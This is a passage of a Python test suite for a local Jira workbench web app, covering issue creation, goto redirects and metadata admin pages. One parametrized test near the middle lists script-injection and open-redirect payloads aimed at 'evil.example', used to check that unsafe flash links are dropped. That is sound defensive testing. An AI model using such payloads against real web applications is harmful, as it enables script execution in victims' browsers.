    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    client = _synced_client(tmp_path, _pushable_config())
    fake = BoardPositionJiraClient()
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: fake)

    response = client.post(
        "/items/SAT-1/board-position",
        data={"project": "SAT", "board": "No Such Board", "target_scope": "active"},
    )

    assert response.status_code == 200
    body = response.json()
    assert body["ok"] is False
    assert "No Such Board" in body["error"]
    assert fake.move_calls == []


def test_post_item_board_position_skips_ranking_when_no_rank_field(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    client = _synced_client(tmp_path, _pushable_config())
    _write_position_board_cache(tmp_path, backlog_keys=["SAT-1", "SAT-2"])
    fake = BoardPositionJiraClient(rank_field=False)
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: fake)

    response = client.post(
        "/items/SAT-1/board-position",
        data={"project": "SAT", "board": "SAT board", "target_scope": "backlog", "before_key": "SAT-2"},
    )

    assert response.status_code == 200
    assert response.json() == {"ok": True}
    assert fake.rank_calls == []


def test_new_issue_page_without_jira_credentials_shows_unavailable_message(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/items/new", params={"project": "SAT"})

    assert response.status_code == 200
    assert "Cannot create an issue here" in response.text


def test_new_issue_page_shows_type_select_before_a_type_is_chosen(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    client = _synced_client(tmp_path, _pushable_config())
    create_client = CreateIssueJiraClient({"Task": {"summary": {}, "description": {}}})
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: create_client)

    response = client.get("/items/new", params={"project": "SAT"})

    assert response.status_code == 200
    # Type is the same custom icon-select widget as the Detail/Items-list
    # pages, not a plain <option> list -- a hidden input still carries the
    # real value, with one data-value="Task" option row in the listbox.
    assert 'class="icon-select"' in response.text
    assert 'name="type"' in response.text
    assert 'data-value="Task"' in response.text
    assert 'name="priority"' not in response.text


def test_new_issue_page_shows_type_specific_fields_once_a_type_is_chosen(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    client = _synced_client(tmp_path, _pushable_config())
    create_client = CreateIssueJiraClient(
        {"Task": {"summary": {}, "description": {}, "priority": {}, "labels": {}}}
    )
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: create_client)

    response = client.get("/items/new", params={"project": "SAT", "type": "Task"})

    assert response.status_code == 200
    assert 'name="priority"' in response.text
    assert 'name="labels"' in response.text
    assert 'name="assignee"' not in response.text


def test_post_new_issue_creates_and_redirects_to_the_new_key(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    client = _synced_client(tmp_path, _pushable_config())
    create_client = CreateIssueJiraClient({"Task": {"summary": {}, "description": {}, "priority": {}}}, new_key="SAT-999")
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: create_client)

    response = client.post(
        "/items/new",
        data={
            "project": "SAT",
            "type": "Task",
            "summary": "A new task",
            "description": "Some details",
            "priority": "High",
        },
        follow_redirects=False,
    )

    assert response.status_code == 303
    assert response.headers["location"].startswith("/items/SAT-999")
    assert create_client.created_fields["summary"] == "A new task"
    assert create_client.created_fields["priority"] == {"name": "High"}


def test_post_new_issue_sends_the_current_users_account_id_as_reporter(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # Regression (#53 review): the form defaults the reporter to the current
    # user's display name, and user_payload sent that name as the accountId
    # when no synced issue carried the user's accountId.
    client = _synced_client(tmp_path, _pushable_config())
    create_client = CreateIssueJiraClient({"Task": {"summary": {}, "description": {}, "reporter": {}}})
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: create_client)

    page = client.get("/items/new", params={"project": "SAT", "type": "Task"})
    assert "Serge Colle" in page.text

    response = client.post(
        "/items/new",
        data={"project": "SAT", "type": "Task", "summary": "s", "description": "d", "reporter": "Serge Colle"},
        follow_redirects=False,
    )

    assert response.status_code == 303
    assert create_client.created_fields["reporter"] == {"accountId": "acc-1"}


def test_post_new_issue_returns_to_the_list_when_return_to_is_given(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    client = _synced_client(tmp_path, _pushable_config())
    create_client = CreateIssueJiraClient({"Task": {"summary": {}, "description": {}}}, new_key="SAT-999")
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: create_client)

    response = client.post(
        "/items/new",
        data={
            "project": "SAT",
            "type": "Task",
            "summary": "A new task",
            "description": "Some details",
            "return_to": "/?project=SAT",
        },
        follow_redirects=False,
    )

    assert response.status_code == 303
    location = response.headers["location"]
    assert location.startswith("/?project=SAT&")
    assert "flash=SAT-999+created" in location
    assert "flash_kind=success" in location


def test_post_new_issue_warns_when_the_created_item_does_not_match_the_list_filter(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # A filter that doesn't happen to include the project/status/component
    # you just picked is a completely ordinary thing to have active -- the
    # new issue would otherwise just silently vanish from the list you land
    # back on, which reads as "creation failed" even though it didn't.
    client = _synced_client(tmp_path, _pushable_config())
    create_client = CreateIssueJiraClient({"Task": {"summary": {}, "description": {}}}, new_key="SAT-999")
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: create_client)

    response = client.post(
        "/items/new",
        data={
            "project": "SAT",
            "type": "Task",
            "summary": "A new task",
            "description": "Some details",
            "return_to": "/?project=PLAT",
        },
        follow_redirects=False,
    )

    assert response.status_code == 303
    location = response.headers["location"]
    assert location.startswith("/?project=PLAT&")
    assert "flash_kind=warning" in location
    assert "flash_href=%2Fitems%2FSAT-999" in location

    list_response = client.get(location, follow_redirects=False)
    assert 'class="flash flash-warning"' in list_response.text
    assert '<a href="/items/SAT-999">' in list_response.text


@pytest.mark.parametrize(
    "flash_href",
    [
        "javascript:alert(1)",
        "JavaScript:alert(1)",
        "data:text/html,<script>alert(1)</script>",
        "vbscript:msgbox(1)",
        "//evil.example",
        "/\\evil.example",
        "/\t/evil.example",
        " javascript:alert(1)",
        "\x01javascript:alert(1)",
        "https://evil.example/",
    ],
)
def test_items_page_flash_link_is_dropped_for_a_non_local_href(tmp_path: Path, flash_href: str) -> None:
    # flash_href comes straight from the query string; HTML escaping keeps
    # the attribute intact but not the URL's scheme, so a crafted link
    # could run script in the workbench origin on click. The message
    # still shows, just without the link.
    client = _synced_client(tmp_path)

    response = client.get("/", params={"flash": "Open details", "flash_kind": "warning", "flash_href": flash_href})

    assert '<p class="flash flash-warning">Open details</p>' in response.text
    assert f'href="{html.escape(flash_href)}"' not in response.text
    assert "evil.example" not in response.text


def test_items_page_flash_link_keeps_a_local_path(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/", params={"flash": "Open details", "flash_href": "/items/SAT-1?tab=comments"})

    assert '<a href="/items/SAT-1?tab=comments">Open details</a>' in response.text


def test_new_issue_page_return_to_round_trips_through_a_type_change_reload(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    client = _synced_client(tmp_path, _pushable_config())
    create_client = CreateIssueJiraClient({"Task": {"summary": {}, "description": {}}})
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: create_client)

    response = client.get(
        "/items/new", params={"project": "SAT", "type": "Task", "return_to": "/?project=SAT&swimlane=component"}
    )

    assert response.status_code == 200
    assert 'name="return_to" value="/?project=SAT&amp;swimlane=component"' in response.text


def test_post_new_issue_requires_summary(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    client = _synced_client(tmp_path, _pushable_config())
    create_client = CreateIssueJiraClient({"Task": {"summary": {}, "description": {}}})
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: create_client)

    response = client.post(
        "/items/new",
        data={"project": "SAT", "type": "Task", "summary": "", "description": "desc"},
        follow_redirects=False,
    )

    assert response.status_code == 303
    assert "/items/new" in response.headers["location"]
    assert "flash_kind=error" in response.headers["location"]
    assert create_client.created_fields is None


def test_post_new_issue_blocked_for_read_only_project(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    client = _synced_client(tmp_path, _pushable_config())
    write_project_registry(tmp_path, (ProjectSettings(key="SAT", read_only=True),))
    create_client = CreateIssueJiraClient({"Task": {"summary": {}, "description": {}}})
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: create_client)

    response = client.post(
        "/items/new",
        data={"project": "SAT", "type": "Task", "summary": "x", "description": "y"},
        follow_redirects=False,
    )

    assert "flash_kind=error" in response.headers["location"]
    assert create_client.created_fields is None


def test_new_issue_page_scopes_component_priority_and_labels_to_the_current_project(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    sync_project(
        SyncConfig(project="SAT", component_field="customfield_10071", jira_dir=tmp_path),
        FakeJiraClient(),
        progress=None,
    )
    write_json(
        tmp_path / "components/other-project/PLAT-1/issue.json",
        {
            "key": "PLAT-1",
            "fields": {
                "summary": "A PLAT issue",
                "issuetype": {"name": "Task"},
                "status": {"name": "Open"},
                "priority": {"name": "Blocker"},
                "labels": ["plat-only-label"],
                "customfield_10071": {"value": "plat-only-component"},
            },
        },
    )
    build_manifest(tmp_path)
    config = WorkbenchConfig(
        projects=(
            ProjectSettings(key="SAT", default=True, component_field="customfield_10071"),
            ProjectSettings(key="PLAT", component_field="customfield_10071"),
        ),
        jira_url="https://example.atlassian.net",
        jira_email="user@example.com",
        jira_api_token="token",
    )
    client = TestClient(create_app(tmp_path, config))
    create_client = CreateIssueJiraClient(
        {"Task": {"summary": {}, "description": {}, "priority": {}, "labels": {}, "customfield_10071": {}}}
    )
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: create_client)

    response = client.get("/items/new", params={"project": "SAT", "type": "Task"})

    assert "plat-only-label" not in response.text
    assert "plat-only-component" not in response.text
    assert "Blocker" not in response.text
    assert "Medium" in response.text  # SAT-1's own priority


def test_new_issue_page_scopes_assignee_options_to_the_current_project(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    sync_project(
        SyncConfig(project="SAT", component_field="customfield_10071", jira_dir=tmp_path),
        FakeJiraClient(),
        progress=None,
    )
    write_json(
        tmp_path / "components/other-project/PLAT-1/issue.json",
        {
            "key": "PLAT-1",
            "fields": {
                "summary": "A PLAT issue",
                "issuetype": {"name": "Task"},
                "status": {"name": "Open"},
                "assignee": {"displayName": "Cross Project User"},
            },
        },
    )
    build_manifest(tmp_path)
    config = WorkbenchConfig(
        projects=(
            ProjectSettings(key="SAT", default=True, component_field="customfield_10071"),
            ProjectSettings(key="PLAT"),
        ),
        jira_url="https://example.atlassian.net",
        jira_email="user@example.com",
        jira_api_token="token",
    )
    client = TestClient(create_app(tmp_path, config))
    create_client = CreateIssueJiraClient({"Task": {"summary": {}, "description": {}, "assignee": {}}})
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: create_client)

    response = client.get("/items/new", params={"project": "SAT", "type": "Task"})

    assignee_start = response.text.index('name="assignee"')
    assignee_widget = response.text[assignee_start : assignee_start + 800]
    assert "Serge Colle" in assignee_widget
    assert "Cross Project User" not in assignee_widget


def test_new_issue_page_priority_is_an_icon_dropdown(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    client = _synced_client(tmp_path, _pushable_config())
    create_client = CreateIssueJiraClient({"Task": {"summary": {}, "description": {}, "priority": {}}})
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: create_client)

    response = client.get("/items/new", params={"project": "SAT", "type": "Task"})

    priority_start = response.text.index('name="priority"')
    priority_widget = response.text[priority_start : priority_start + 800]
    assert 'class="icon-select"' in response.text[max(0, priority_start - 400) : priority_start + 800]
    assert "<svg" in priority_widget or "<svg" in response.text[max(0, priority_start - 400) : priority_start]


def test_new_issue_page_labels_field_is_a_tag_input_not_checkboxes(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    client = _synced_client(tmp_path, _pushable_config())
    create_client = CreateIssueJiraClient({"Task": {"summary": {}, "description": {}, "labels": {}}})
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: create_client)

    response = client.get("/items/new", params={"project": "SAT", "type": "Task"})

    labels_start = response.text.index('<div class="detail-field-full">')
    labels_section = response.text[labels_start : labels_start + 500]
    assert 'type="checkbox"' not in labels_section
    assert 'name="labels"' in labels_section
    assert "<datalist" in labels_section


def test_new_issue_page_uses_the_compact_fields_grid(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    client = _synced_client(tmp_path, _pushable_config())
    create_client = CreateIssueJiraClient({"Task": {"summary": {}, "description": {}, "priority": {}}})
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: create_client)

    response = client.get("/items/new", params={"project": "SAT", "type": "Task"})

    assert '<div class="detail-fields">' in response.text
    assert '<div class="detail-field">' in response.text
    assert "<table>" not in response.text


def test_new_issue_page_caches_createmeta_across_requests(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    # A live issue_createmeta call is what made picking a Type feel slow --
    # the Type field auto-submits a reload on every change, so without a
    # per-process cache (matching the TUI's own app.issue_type_fields_cache)
    # every single click re-fetched the full create-metadata from Jira.
    client = _synced_client(tmp_path, _pushable_config())
    create_client = CreateIssueJiraClient({"Task": {"summary": {}, "description": {}}})
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: create_client)

    client.get("/items/new", params={"project": "SAT"})
    client.get("/items/new", params={"project": "SAT", "type": "Task"})
    client.post(
        "/items/new",
        data={"project": "SAT", "type": "Task", "summary": "x", "description": "y"},
        follow_redirects=False,
    )

    assert create_client.createmeta_calls == 1


def test_post_new_issue_blocks_a_required_custom_field_left_blank(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    client = _synced_client(tmp_path, _pushable_config())
    create_client = CreateIssueJiraClient(
        {"Task": {"summary": {}, "description": {}, "priority": {"required": True}}}
    )
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: create_client)

    response = client.post(
        "/items/new",
        data={"project": "SAT", "type": "Task", "summary": "x", "description": "y", "priority": ""},
        follow_redirects=False,
    )

    assert response.status_code == 303
    assert "flash_kind=error" in response.headers["location"]
    assert create_client.created_fields is None


def test_post_new_issue_allows_a_required_custom_field_when_filled(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    client = _synced_client(tmp_path, _pushable_config())
    create_client = CreateIssueJiraClient(
        {"Task": {"summary": {}, "description": {}, "priority": {"required": True}}}
    )
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: create_client)

    response = client.post(
        "/items/new",
        data={"project": "SAT", "type": "Task", "summary": "x", "description": "y", "priority": "High"},
        follow_redirects=False,
    )

    assert response.status_code == 303
    assert response.headers["location"].startswith("/items/SAT-999")
    assert create_client.created_fields["priority"] == {"name": "High"}


def test_new_issue_page_marks_a_required_field_for_client_side_validation(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    client = _synced_client(tmp_path, _pushable_config())
    create_client = CreateIssueJiraClient(
        {"Task": {"summary": {}, "description": {}, "priority": {"required": True}}}
    )
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: create_client)

    response = client.get("/items/new", params={"project": "SAT", "type": "Task"})

    priority_start = response.text.index('name="priority"')
    priority_widget = response.text[priority_start : priority_start + 60]
    assert "required" in priority_widget
    assert "jiraWbValidateRequired" in response.text


def test_new_issue_page_prefills_defaults_from_epic(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    client = _synced_client(tmp_path, _pushable_config())
    create_client = CreateIssueJiraClient({"Task": {"summary": {}, "description": {}}})
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: create_client)

    response = client.get("/items/new", params={"project": "SAT", "epic": "SAT-1"})

    assert response.status_code == 200
    assert 'value="SAT-1"' in response.text  # hidden epic field round-trips


def test_items_page_has_new_issue_link(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/")

    assert 'href="/items/new?return_to=' in response.text


def test_goto_redirects_to_the_matching_item(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/goto", params={"goto_key": "SAT-1"}, follow_redirects=False)

    assert response.status_code == 303
    assert response.headers["location"] == "/items/SAT-1"


def test_goto_normalizes_case_and_whitespace(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/goto", params={"goto_key": "  sat-1  "}, follow_redirects=False)

    assert response.headers["location"] == "/items/SAT-1"


def test_goto_rejects_a_malformed_key(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/goto", params={"goto_key": "not a key"}, follow_redirects=False)

    assert response.status_code == 303
    location = response.headers["location"]
    assert location.startswith("/?")
    assert "flash_kind=error" in location
    assert "doesn" in location  # "doesn't look like a Jira issue key"


def test_goto_reports_a_key_that_is_not_synced_locally(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/goto", params={"goto_key": "SAT-999"}, follow_redirects=False)

    assert response.status_code == 303
    location = response.headers["location"]
    assert location.startswith("/?")
    assert "flash_kind=error" in location
    assert "not+synced+locally" in location


def test_goto_with_no_key_just_goes_to_the_list(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/goto", params={"goto_key": ""}, follow_redirects=False)

    assert response.headers["location"] == "/"


def test_items_page_has_a_goto_box_in_the_sidebar(tmp_path: Path) -> None:
    client = _synced_client(tmp_path)

    response = client.get("/")

    aside = response.text[response.text.index("<aside") : response.text.index("</aside>")]
    assert 'action="/goto"' in aside
    assert 'name="goto_key"' in aside


def test_item_detail_page_has_a_goto_box_in_the_sidebar_too(tmp_path: Path) -> None:
    # The Goto box lives in page()'s shared sidebar template, not any one
    # page's own sidebar_extra -- it should show up everywhere, not just
    # the Items list.
    client = _synced_client(tmp_path)

    response = client.get("/items/SAT-1")

    aside = response.text[response.text.index("<aside") : response.text.index("</aside>")]
    assert 'action="/goto"' in aside
    assert 'name="goto_key"' in aside


def test_new_issue_page_goto_box_rides_the_shared_outer_form(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # New Issue's own page still wraps its whole body in one <form
    # method="get"> (form_wrapped defaults to True there) -- the Goto box
    # can't have its own nested <form> in that case, so it instead rides
    # that outer form via a formaction-overridden submit button, the same
    # override trick already used for the page's own "Create issue" button.
    client = _synced_client(tmp_path, _pushable_config())
    create_client = CreateIssueJiraClient({"Task": {"summary": {}, "description": {}}})
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: create_client)

    response = client.get("/items/new", params={"project": "SAT"})

    aside = response.text[response.text.index("<aside") : response.text.index("</aside>")]
    assert "<form" not in aside
    assert 'formaction="/goto"' in aside
    assert 'name="goto_key"' in aside


def test_post_meta_version_add_creates_and_redirects(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    client = TestClient(create_app(tmp_path, _pushable_config()))
    fake = ApiClient()
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: fake)

    response = client.post(
        "/meta/versions/add", data={"project": "SAT", "name": "kube 2.0.0"}, follow_redirects=False
    )

    assert response.status_code == 303
    assert "flash=created" in response.headers["location"]
    assert any(call[0] == "add_version" for call in fake.calls)


def test_post_meta_version_rename(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    client = TestClient(create_app(tmp_path, _pushable_config()))
    fake = ApiClient()
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: fake)

    response = client.post(
        "/meta/versions/rename",
        data={"project": "SAT", "identifier": "10000", "new_name": "helm-chart-sa 3.5.0"},
        follow_redirects=False,
    )

    assert response.status_code == 303
    assert "flash=renamed" in response.headers["location"]
    assert any(call[0] == "update_version" for call in fake.calls)


def test_post_meta_version_release(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    client = TestClient(create_app(tmp_path, _pushable_config()))
    fake = ApiClient()
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: fake)

    response = client.post(
        "/meta/versions/release", data={"project": "SAT", "identifier": "10000"}, follow_redirects=False
    )

    assert response.status_code == 303
    assert "flash_kind=error" not in response.headers["location"]
    assert any(call[0] == "update_version" and call[1][4] is True for call in fake.calls)


def test_post_meta_version_archive(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    client = TestClient(create_app(tmp_path, _pushable_config()))
    fake = ApiClient()
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: fake)

    response = client.post(
        "/meta/versions/archive", data={"project": "SAT", "identifier": "10000"}, follow_redirects=False
    )

    assert response.status_code == 303
    assert any(call[0] == "update_version" and call[1][3] is True for call in fake.calls)


def test_post_meta_version_delete(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    client = TestClient(create_app(tmp_path, _pushable_config()))
    fake = ApiClient()
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: fake)

    response = client.post(
        "/meta/versions/delete", data={"project": "SAT", "identifier": "10000"}, follow_redirects=False
    )

    assert response.status_code == 303
    assert any(call[0] == "delete_version" for call in fake.calls)


def test_post_meta_version_add_without_credentials_flashes_error(tmp_path: Path) -> None:
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.post("/meta/versions/add", data={"project": "SAT", "name": "x"}, follow_redirects=False)

    assert "flash_kind=error" in response.headers["location"]


def test_post_meta_component_add(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    client = TestClient(create_app(tmp_path, _pushable_config()))
    fake = ApiClient()
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: fake)

    response = client.post(
        "/meta/components/add", data={"project": "SAT", "name": "new-component"}, follow_redirects=False
    )

    assert response.status_code == 303
    assert any(call[0] == "create_component" for call in fake.calls)


def test_post_meta_component_field_option_add(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    config = WorkbenchConfig(
        projects=(ProjectSettings(key="SAT", default=True, component_field="customfield_10071"),),
        jira_url="https://example.atlassian.net",
        jira_email="user@example.com",
        jira_api_token="token",
    )
    client = TestClient(create_app(tmp_path, config))
    fake = ApiClient()
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: fake)

    response = client.post(
        "/meta/components/add-option",
        data={"project": "SAT", "name": "puppy", "context_id": "999"},
        follow_redirects=False,
    )

    assert response.status_code == 303
    assert any(call[0] == "add_custom_field_option" for call in fake.calls)


def test_post_meta_board_add_creates_local_board(tmp_path: Path) -> None:
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.post(
        "/meta/boards/add",
        data={"project": "SAT", "name": "My Filter", "board_project": "SAT", "status": "To Do, In Progress"},
        follow_redirects=False,
    )

    assert response.status_code == 303
    assert "flash=created" in response.headers["location"]
    from jira_workbench.metadata import load_board_settings

    settings = load_board_settings(tmp_path)
    assert settings["localBoards"][0]["name"] == "My Filter"
    assert settings["localBoards"][0]["fieldFilters"] == {"project": ["SAT"], "status": ["To Do", "In Progress"]}


def test_post_meta_board_delete(tmp_path: Path) -> None:
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))
    client.post("/meta/boards/add", data={"project": "SAT", "name": "My Filter"}, follow_redirects=False)

    response = client.post("/meta/boards/delete", data={"project": "SAT", "name": "My Filter"}, follow_redirects=False)

    assert response.status_code == 303
    from jira_workbench.metadata import load_board_settings

    assert load_board_settings(tmp_path)["localBoards"] == []


def test_post_meta_board_toggle_active_for_a_jira_board(tmp_path: Path) -> None:
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.post(
        "/meta/boards/toggle-active",
        data={"project": "SAT", "kind": "jira", "identifier": "32", "active": "0"},
        follow_redirects=False,
    )

    assert response.status_code == 303
    from jira_workbench.metadata import load_board_settings

    assert "32" in load_board_settings(tmp_path)["disabledBoardIds"]


def test_post_meta_label_rename_bulk_edits_and_pushes(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    client = _synced_client(tmp_path, _pushable_config())
    # load_manifest_items() re-derives "labels" from each issue's own real
    # synced issue.json (via with_local_index_fields), not from whatever's
    # written into manifest.json directly -- so the fixture issue itself
    # needs the label, then the manifest rebuilt from it.
    issue_path = tmp_path / "components/api-team/SAT-1/issue.json"
    issue = read_json(issue_path)
    issue["fields"]["labels"] = ["urgent"]
    write_json(issue_path, issue)
    build_manifest(tmp_path)
    push_client = PushJiraClient(updated="2026-07-20T00:00:01.000+0000")
    monkeypatch.setattr(jira_workbench.service, "jira_api_client", lambda _config: push_client)

    response = client.post(
        "/meta/labels/rename",
        data={"project": "SAT", "label": "urgent", "new_name": "critical"},
        follow_redirects=False,
    )

    assert response.status_code == 303
    assert "flash_kind=error" not in response.headers["location"]
    shadow = load_shadow(tmp_path, "SAT-1")
    assert shadow is None  # pushed and cleared


def test_post_meta_label_delete_skips_issues_in_read_only_projects(tmp_path: Path) -> None:
    client = _synced_client(tmp_path, _pushable_config())
    issue_path = tmp_path / "components/api-team/SAT-1/issue.json"
    issue = read_json(issue_path)
    issue["fields"]["labels"] = ["urgent"]
    write_json(issue_path, issue)
    build_manifest(tmp_path)
    write_project_registry(tmp_path, (ProjectSettings(key="SAT", read_only=True),))

    response = client.post(
        "/meta/labels/delete", data={"project": "SAT", "label": "urgent"}, follow_redirects=False
    )

    assert "flash_kind=error" in response.headers["location"]
    assert "read-only" in response.headers["location"].lower()
    # never touched -- the project's own read-only registry blocked it before any edit
    assert load_shadow(tmp_path, "SAT-1") is None


def test_post_meta_label_delete_with_no_matching_issues_flashes_error(tmp_path: Path) -> None:
    client = _synced_client(tmp_path, _pushable_config())
    write_json(tmp_path / "manifest.json", {"workItems": []})

    response = client.post(
        "/meta/labels/delete", data={"project": "SAT", "label": "nope"}, follow_redirects=False
    )

    assert "flash_kind=error" in response.headers["location"]


def test_meta_versions_page_shows_add_form_and_row_actions(tmp_path: Path) -> None:
    write_json(
        tmp_path / "meta/SAT/versions.json",
        {"project": "SAT", "versions": [{"id": "1", "name": "helm-chart-sa 3.4.0", "released": False}]},
    )
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/meta/versions", params={"project": "SAT"})

    assert 'action="/meta/versions/add"' in response.text
    assert 'action="/meta/versions/rename"' in response.text
    assert 'action="/meta/versions/release"' in response.text
    assert 'action="/meta/versions/archive"' in response.text
    assert 'action="/meta/versions/delete"' in response.text


def test_meta_versions_page_hides_archived_versions_by_default(tmp_path: Path) -> None:
    write_json(
        tmp_path / "meta/SAT/versions.json",
        {
            "project": "SAT",
            "versions": [
                {"id": "1", "name": "sat-current", "released": False, "archived": False},
                {"id": "2", "name": "sat-old", "released": True, "archived": True},
            ],
        },
    )
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/meta/versions", params={"project": "SAT"})

    assert "sat-current" in response.text
    assert "sat-old" not in response.text
    checkbox_start = response.text.index('name="show_archived"')
    assert "checked" not in response.text[checkbox_start : checkbox_start + 40]


def test_meta_versions_page_hides_a_version_named__archived_even_though_not_flagged(tmp_path: Path) -> None:
    write_json(
        tmp_path / "meta/SAT/versions.json",
        {
            "project": "SAT",
            "versions": [
                {"id": "1", "name": "sat-current", "released": False, "archived": False},
                {"id": "2", "name": "_archived", "released": False, "archived": False},
            ],
        },
    )
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/meta/versions", params={"project": "SAT"})
    assert "sat-current" in response.text
    # "_archived" alone would also match the "show_archived" checkbox's
    # own name attribute -- the version's own table cell is what matters.
    assert "<td>_archived</td>" not in response.text

    revealed = client.get("/meta/versions", params={"project": "SAT", "show_archived": "1"})
    assert "<td>_archived</td>" in revealed.text
    # The Archived column reflects the computed decision (True), not
    # Jira's own raw (False) flag, so the admin table doesn't contradict
    # the exclusion above.
    row_start = revealed.text.index("<td>_archived</td>")
    row_end = revealed.text.index("</tr>", row_start)
    assert "<td>True</td>" in revealed.text[row_start:row_end]


def test_meta_versions_page_shows_archived_versions_when_checkbox_is_on(tmp_path: Path) -> None:
    write_json(
        tmp_path / "meta/SAT/versions.json",
        {
            "project": "SAT",
            "versions": [
                {"id": "1", "name": "sat-current", "released": False, "archived": False},
                {"id": "2", "name": "sat-old", "released": True, "archived": True},
            ],
        },
    )
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/meta/versions", params={"project": "SAT", "show_archived": "1"})

    assert "sat-current" in response.text
    assert "sat-old" in response.text
    checkbox_start = response.text.index('name="show_archived"')
    assert "checked" in response.text[checkbox_start : checkbox_start + 40]


def test_meta_versions_page_archived_checkbox_auto_submits(tmp_path: Path) -> None:
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/meta/versions", params={"project": "SAT"})

    checkbox_start = response.text.index('name="show_archived"')
    checkbox = response.text[checkbox_start : checkbox_start + 100]
    assert 'onchange="this.form.submit()"' in checkbox


def test_meta_boards_page_shows_add_local_board_form(tmp_path: Path) -> None:
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/meta/boards", params={"project": "SAT"})

    assert 'action="/meta/boards/add"' in response.text


def test_meta_labels_page_lists_labels_with_actions(tmp_path: Path) -> None:
    write_json(
        tmp_path / "manifest.json",
        {"workItems": [{"key": "SAT-1", "project": "SAT", "labels": ["urgent", "bug"]}]},
    )
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

    response = client.get("/meta/labels", params={"project": "SAT"})

    assert response.status_code == 200
    assert "urgent" in response.text
    assert 'action="/meta/labels/rename"' in response.text
    assert 'action="/meta/labels/delete"' in response.text


def test_meta_section_pages_allow_multiple_forms(tmp_path: Path) -> None:
    client = TestClient(create_app(tmp_path, WorkbenchConfig()))

